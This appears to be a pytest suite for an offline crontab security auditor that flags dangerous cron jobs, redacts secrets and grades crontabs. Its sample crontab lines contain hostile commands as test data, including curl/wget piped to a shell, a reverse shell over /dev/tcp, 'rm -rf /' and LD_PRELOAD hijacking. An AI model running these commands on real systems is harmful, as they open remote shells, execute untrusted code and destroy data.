"""Tests for the Crontab Security Auditor.

All crontab text here is sample data for the offline auditor; no job
is ever executed. Secrets in samples are fake.
"""

import io
import json
import os
import sys

sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))

import cli
import db as dbmod
from app import create_app
from checker import (
    audit_crontab,
    describe_schedule,
    grade_for,
    parse_field,
    parse_schedule,
    redact_secrets,
    runs_per_day,
)
from demo_data import DEMO_CRONTABS, run_demo
from report import to_markdown

HEADER = "MAILTO=admin@example.com\nPATH=/usr/local/bin:/usr/bin:/bin\n"


def checks(result):
    return [f["check"] for f in result["findings"]]


def audit(text, system=False):
    return audit_crontab(HEADER + text, system=system)


# --- schedule parsing ---------------------------------------------------

def test_parse_field_star_and_step():
    assert parse_field("*", 0, 59, {}) == set(range(60))
    assert parse_field("*/15", 0, 59, {}) == {0, 15, 30, 45}


def test_parse_field_range_list_and_names():
    assert parse_field("1-5", 0, 7, {}) == {1, 2, 3, 4, 5}
    assert parse_field("0,30", 0, 59, {}) == {0, 30}
    from checker import DOW_NAMES, MONTH_NAMES
    assert parse_field("mon-fri", 0, 7, DOW_NAMES) == {1, 2, 3, 4, 5}
    assert parse_field("jan", 1, 12, MONTH_NAMES) == {1}


def test_parse_field_invalid():
    assert parse_field("99", 0, 59, {}) is None
    assert parse_field("*/0", 0, 59, {}) is None
    assert parse_field("abc", 0, 59, {}) is None
    assert parse_field("5-2", 0, 59, {}) is None
    assert parse_field("", 0, 59, {}) is None


def test_parse_schedule_errors():
    parsed, errors = parse_schedule(["99", "2", "*", "*", "*"])
    assert errors and "minute" in errors[0]
    parsed, errors = parse_schedule(["30", "2", "*", "*", "1-5"])
    assert not errors and parsed["minute"] == {30}


def test_describe_schedule():
    parsed, _ = parse_schedule(["30", "2", "*", "*", "*"])
    assert describe_schedule("30 2 * * *", parsed) == "at 02:30"
    parsed, _ = parse_schedule(["*/5", "*", "*", "*", "*"])
    assert describe_schedule("*/5 * * * *", parsed) == "every 5 minutes"
    parsed, _ = parse_schedule(["0", "7", "*", "*", "1-5"])
    assert "Monday-Friday" in describe_schedule("0 7 * * 1-5", parsed)
    assert describe_schedule("@reboot", {}) == "at every boot"
    assert describe_schedule("@daily", {}) == "every day at 00:00"


def test_runs_per_day():
    parsed, _ = parse_schedule(["*", "*", "*", "*", "*"])
    assert runs_per_day("* * * * *", parsed) == 1440
    parsed, _ = parse_schedule(["0", "2", "*", "*", "*"])
    assert runs_per_day("0 2 * * *", parsed) == 1
    assert runs_per_day("@hourly", {}) == 24
    assert runs_per_day("@reboot", {}) == 0


def test_grade_boundaries():
    assert grade_for(100) == "A" and grade_for(90) == "A"
    assert grade_for(89) == "B" and grade_for(75) == "B"
    assert grade_for(74) == "C" and grade_for(60) == "C"
    assert grade_for(59) == "D" and grade_for(40) == "D"
    assert grade_for(39) == "F" and grade_for(0) == "F"


# --- parsing structure ----------------------------------------------------

def test_parses_comments_env_and_jobs():
    result = audit("# comment\n\n30 2 * * * /usr/bin/true\n")
    assert result["stats"]["comments"] == 1
    assert result["stats"]["env_vars"] == 2
    assert result["stats"]["jobs"] == 1
    assert result["jobs"][0]["description"] == "at 02:30"


def test_system_user_column():
    result = audit("30 2 * * * backup /usr/bin/true\n", system=True)
    assert result["jobs"][0]["user"] == "backup"
    assert result["jobs"][0]["command"] == "/usr/bin/true"


def test_known_user_autodetected_without_system_flag():
    result = audit("30 2 * * * root /usr/bin/certbot renew\n")
    assert result["jobs"][0]["user"] == "root"


def test_user_crontab_command_not_mistaken_for_user():
    result = audit("30 2 * * * /usr/bin/true\n")
    assert result["jobs"][0]["user"] is None


def test_invalid_line_and_schedule_flagged():
    result = audit("not a cron line\n99 2 * * * /usr/bin/true\n")
    assert "parse-error" in checks(result)
    assert "invalid-schedule" in checks(result)


def test_empty_input_no_jobs():
    result = audit_crontab("")
    assert result["stats"]["jobs"] == 0
    assert "no-jobs" in checks(result)


def test_duplicate_job_flagged():
    line = "30 2 * * * /usr/bin/true\n"
    result = audit(line + line)
    assert "duplicate-job" in checks(result)


# --- dangerous patterns ---------------------------------------------------

def test_curl_pipe_sh_critical():
    result = audit("0 3 * * * /usr/bin/curl -s https://x.example/a.sh | sh\n")
    hits = [f for f in result["findings"]
            if f["check"] == "remote-code-execution"]
    assert hits and hits[0]["severity"] == "critical"


def test_wget_pipe_bash_and_process_substitution():
    assert "remote-code-execution" in checks(
        audit("0 3 * * * wget -qO- https://x.example/a | bash\n"))
    assert "remote-code-execution" in checks(
        audit("0 3 * * * bash <(curl -s https://x.example/a)\n"))


def test_plain_http_and_insecure_tls():
    result = audit("0 3 * * * /usr/bin/curl -k http://x.example/a.tgz"
                   " -o /var/tmp/a.tgz\n")
    assert "plain-http" in checks(result)
    assert "tls-verification-off" in checks(result)


def test_reverse_shell_pattern():
    result = audit("@reboot /bin/bash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n")
    assert "reverse-shell" in checks(result)


def test_rm_rf_root_and_wildcard():
    assert "wildcard-deletion" in checks(audit("0 3 * * * rm -rf /\n"))
    result = audit("0 3 * * * rm -rf $DIR/*\n")
    hits = [f for f in result["findings"]
            if f["check"] == "wildcard-deletion"]
    assert hits and hits[0]["severity"] in ("critical", "high")


def test_find_root_delete():
    result = audit("0 3 * * * /usr/bin/find / -name '*.tmp' -delete\n")
    assert "wildcard-deletion" in checks(result)


def test_chmod_777():
    result = audit("0 3 * * * /bin/chmod -R 777 /var/www\n")
    hits = [f for f in result["findings"] if f["check"] == "chmod-777"]
    assert hits and hits[0]["severity"] == "high"


def test_tmp_and_downloads_scripts():
    assert "tmp-script" in checks(audit("0 3 * * * /tmp/job.sh\n"))
    assert "tmp-script" in checks(audit("0 3 * * * /dev/shm/job.sh\n"))
    assert "downloads-script" in checks(
        audit("0 3 * * * ~/Downloads/job.sh\n"))


def test_tmp_output_file_is_not_a_script():
    result = audit("30 1 * * * /usr/bin/mysqldump mydb > /tmp/dump.sql\n")
    assert "tmp-script" not in checks(result)


def test_plaintext_secrets_flagged_and_redacted():
    result = audit("0 6 * * * API_TOKEN=fake-value-1 /usr/local/bin/x.sh\n"
                   "0 7 * * * mysqldump -u admin -pFakePass1 mydb\n")
    assert checks(result).count("plaintext-secret") == 2
    blob = json.dumps(result)
    assert "fake-value-1" not in blob
    assert "FakePass1" not in blob
    assert "***" in blob


def test_redact_secrets_variants():
    assert "hunter2" not in redact_secrets("password=hunter2 run")
    assert "xyz987" not in redact_secrets("AWS_SECRET_ACCESS_KEY=xyz987")
    assert "AKIA" not in redact_secrets("key AKIAIOSFODNN7EXAMPLE end")
    assert "pass123" not in redact_secrets(
        "https://user:pass123@example.com/x")
    # A path to a token file is not itself a secret.
    assert "/etc/token" in redact_secrets("TOKEN_FILE=/etc/token run")


def test_secret_env_var_flagged_and_redacted():
    result = audit_crontab("MAILTO=a@example.com\n"
                           "DB_PASSWORD=fake-value-2\n"
                           "0 3 * * * /usr/bin/true\n")
    assert "plaintext-secret" in checks(result)
    assert "fake-value-2" not in json.dumps(result)


# --- root, PATH, frequency, output, locking -------------------------------

def test_root_unnecessary_vs_maintenance():
    result = audit("0 4 * * * root /usr/local/bin/thumbs.sh\n", system=True)
    hits = [f for f in result["findings"] if f["check"] == "root-job"]
    assert hits and hits[0]["severity"] == "medium"
    result = audit("17 3 * * * root /usr/bin/certbot renew\n", system=True)
    hits = [f for f in result["findings"] if f["check"] == "root-job"]
    assert hits and hits[0]["severity"] == "info"
    assert result["score"] == 100


def test_sudo_job_flagged():
    result = audit("0 4 * * * sudo /usr/local/bin/job.sh\n")
    assert "root-job" in checks(result)


def test_unsafe_path_env():
    result = audit_crontab("MAILTO=a@example.com\nPATH=.:/tmp:/usr/bin\n"
                           "0 3 * * * /usr/bin/true\n")
    hits = [f for f in result["findings"] if f["check"] == "path-hijack"]
    assert hits and hits[0]["severity"] == "high"


def test_ld_preload_critical():
    result = audit_crontab("MAILTO=a@example.com\nLD_PRELOAD=/tmp/x.so\n"
                           "0 3 * * * /usr/bin/true\n")
    hits = [f for f in result["findings"]
            if f["check"] == "library-hijack"]
    assert hits and hits[0]["severity"] == "critical"


def test_relative_command_flagged():
    result = audit("0 3 * * * backup.sh\n")
    assert "relative-command" in checks(result)
    result = audit("0 3 * * * /usr/local/bin/backup.sh\n")
    assert "relative-command" not in checks(result)


def test_overly_frequent_jobs():
    result = audit("* * * * * /usr/bin/true\n")
    hits = [f for f in result["findings"] if f["check"] == "too-frequent"]
    assert hits and hits[0]["severity"] == "high"
    result = audit("*/5 * * * * /usr/bin/true\n")
    hits = [f for f in result["findings"] if f["check"] == "too-frequent"]
    assert hits and hits[0]["severity"] == "medium"
    result = audit("0 * * * * /usr/bin/true\n")
    assert "too-frequent" not in checks(result)


def test_reboot_risky_vs_plain():
    result = audit("@reboot root /tmp/boot.sh\n", system=True)
    hits = [f for f in result["findings"] if f["check"] == "reboot-job"]
    assert hits and hits[0]["severity"] == "high"
    result = audit("@reboot /usr/local/bin/warm-cache.sh\n")
    hits = [f for f in result["findings"] if f["check"] == "reboot-job"]
    assert hits and hits[0]["severity"] == "low"


def test_output_discarded_variants():
    result = audit("0 3 * * * /usr/bin/true >/dev/null 2>&1\n")
    hits = [f for f in result["findings"]
            if f["check"] == "output-discarded"
            and f["line"] is not None]
    assert hits and hits[0]["severity"] == "medium"
    result = audit("0 3 * * * /usr/bin/true 2>/dev/null\n")
    hits = [f for f in result["findings"]
            if f["check"] == "output-discarded" and f["line"] is not None]
    assert hits and hits[0]["severity"] == "low"


def test_empty_mailto_and_missing_mailto():
    result = audit_crontab('MAILTO=""\n0 3 * * * /usr/bin/true\n')
    assert "output-discarded" in checks(result)
    result = audit_crontab("0 3 * * * /usr/bin/true\n")
    assert any("MAILTO" in f["title"] for f in result["findings"])


def test_long_job_locking():
    result = audit("0 2 * * * /usr/bin/rsync -a /home/k/ server:/b/\n")
    assert "no-locking" in checks(result)
    result = audit("0 2 * * * /usr/bin/flock -n /var/lock/b.lock"
                   " /usr/bin/rsync -a /home/k/ server:/b/\n")
    assert "no-locking" not in checks(result)


def test_unescaped_percent():
    result = audit("0 3 * * * /bin/date +%Y >> /var/log/date.log\n")
    assert "percent-sign" in checks(result)
    result = audit(r"0 3 * * * /bin/date +\%Y >> /var/log/date.log" + "\n")
    assert "percent-sign" not in checks(result)


def test_findings_sorted_by_severity_with_line_numbers():
    result = run_demo("risky")
    order = ["critical", "high", "medium", "low", "info"]
    severities = [order.index(f["severity"]) for f in result["findings"]]
    assert severities == sorted(severities)
    assert all(f["fix"] for f in result["findings"])


# --- demos, scoring, report ------------------------------------------------

def test_demo_scores():
    safe, mixed, risky = (run_demo(k) for k in ("safe", "mixed", "risky"))
    assert safe["score"] == 100 and safe["grade"] == "A"
    assert 60 <= mixed["score"] < 90
    assert risky["score"] == 0 and risky["grade"] == "F"
    assert safe["score"] > mixed["score"] > risky["score"]
    assert run_demo("nope") is None
    assert set(DEMO_CRONTABS) == {"safe", "risky", "mixed"}


def test_risky_demo_covers_main_checks():
    found = set(checks(run_demo("risky")))
    for expected in ("remote-code-execution", "tmp-script", "chmod-777",
                     "plaintext-secret", "wildcard-deletion",
                     "too-frequent", "reboot-job", "output-discarded",
                     "root-job", "path-hijack", "downloads-script",
                     "no-locking"):
        assert expected in found, expected


def test_markdown_report():
    md = to_markdown(run_demo("mixed"))
    assert "# Crontab Security Audit" in md
    assert "**Score:**" in md
    assert "## Jobs" in md and "## Findings" in md
    assert "BY: KADIM Mohamed" in md
    risky_md = to_markdown(run_demo("risky"))
    assert "FakeSecret123" not in risky_md
    assert "fake-token" not in risky_md


# --- database ---------------------------------------------------------------

def test_db_roundtrip_without_secrets(tmp_path):
    db_path = str(tmp_path / "audits.db")
    result = audit("0 6 * * * API_TOKEN=fake-value-3 /usr/local/bin/x.sh\n")
    with dbmod.init_db(db_path) as conn:
        audit_id = dbmod.save_audit(conn, result)
        rows = dbmod.list_audits(conn)
        loaded = dbmod.get_audit(conn, audit_id)
    assert rows and rows[0]["id"] == audit_id
    assert loaded["score"] == result["score"]
    assert loaded["findings"] == result["findings"]
    assert "fake-value-3" not in json.dumps(loaded)
    with dbmod.init_db(db_path) as conn:
        assert dbmod.get_audit(conn, 9999) is None


# --- CLI ----------------------------------------------------------------------

def test_cli_demo_and_list(tmp_path, capsys):
    db_path = str(tmp_path / "cli.db")
    assert cli.main(["--demo", "safe", "--db", db_path]) == 0
    out = capsys.readouterr().out
    assert "100/100" in out and "Saved as audit #1" in out
    assert cli.main(["--list", "--db", db_path]) == 0
    assert "Safe crontab" in capsys.readouterr().out
    assert cli.main(["--list-demos"]) == 0
    assert "risky" in capsys.readouterr().out


def test_cli_file_out_and_fail_under(tmp_path, capsys):
    cron_file = tmp_path / "crontab.txt"
    cron_file.write_text(HEADER + "* * * * * curl https://x.example/a | sh\n")
    out_file = tmp_path / "report.md"
    code = cli.main(["--file", str(cron_file), "--db",
                     str(tmp_path / "cli.db"), "--out", str(out_file),
                     "--fail-under", "70"])
    assert code == 1
    assert "Crontab Security Audit" in out_file.read_text()
    capsys.readouterr()


def test_cli_missing_file(tmp_path):
    assert cli.main(["--file", str(tmp_path / "nope"),
                     "--db", str(tmp_path / "cli.db")]) == 2


# --- Flask UI -------------------------------------------------------------------

def test_flask_index_demo_and_report(tmp_path):
    app = create_app(str(tmp_path / "web.db"))
    app.config["TESTING"] = True
    client = app.test_client()
    assert client.get("/").status_code == 200
    resp = client.post("/audit", data={"demo": "risky"})
    assert resp.status_code == 302
    report = client.get(resp.headers["Location"])
    assert report.status_code == 200
    assert b"0/100" in report.data
    assert b"FakeSecret123" not in report.data
    md = client.get(resp.headers["Location"] + ".md")
    assert md.status_code == 200
    assert b"Crontab Security Audit" in md.data
    assert client.post("/audit", data={"demo": "nope"}).status_code == 404
    assert client.get("/audit/9999").status_code == 404


def test_flask_paste_and_upload(tmp_path):
    app = create_app(str(tmp_path / "web.db"))
    app.config["TESTING"] = True
    client = app.test_client()
    resp = client.post("/audit", data={
        "name": "Mine", "system": "on",
        "crontab": HEADER + "30 2 * * * root /usr/bin/certbot renew\n",
    })
    assert resp.status_code == 302
    page = client.get(resp.headers["Location"])
    assert b"100/100" in page.data and b"certbot" in page.data
    resp = client.post("/audit", data={
        "name": "Upload",
        "file": (io.BytesIO((HEADER + "0 3 * * * /tmp/x.sh\n").encode()),
                 "crontab.txt"),
    }, content_type="multipart/form-data")
    assert resp.status_code == 302
    page = client.get(resp.headers["Location"])
    assert b"world-writable" in page.data
    assert client.post("/audit", data={"crontab": "  "}).status_code == 400
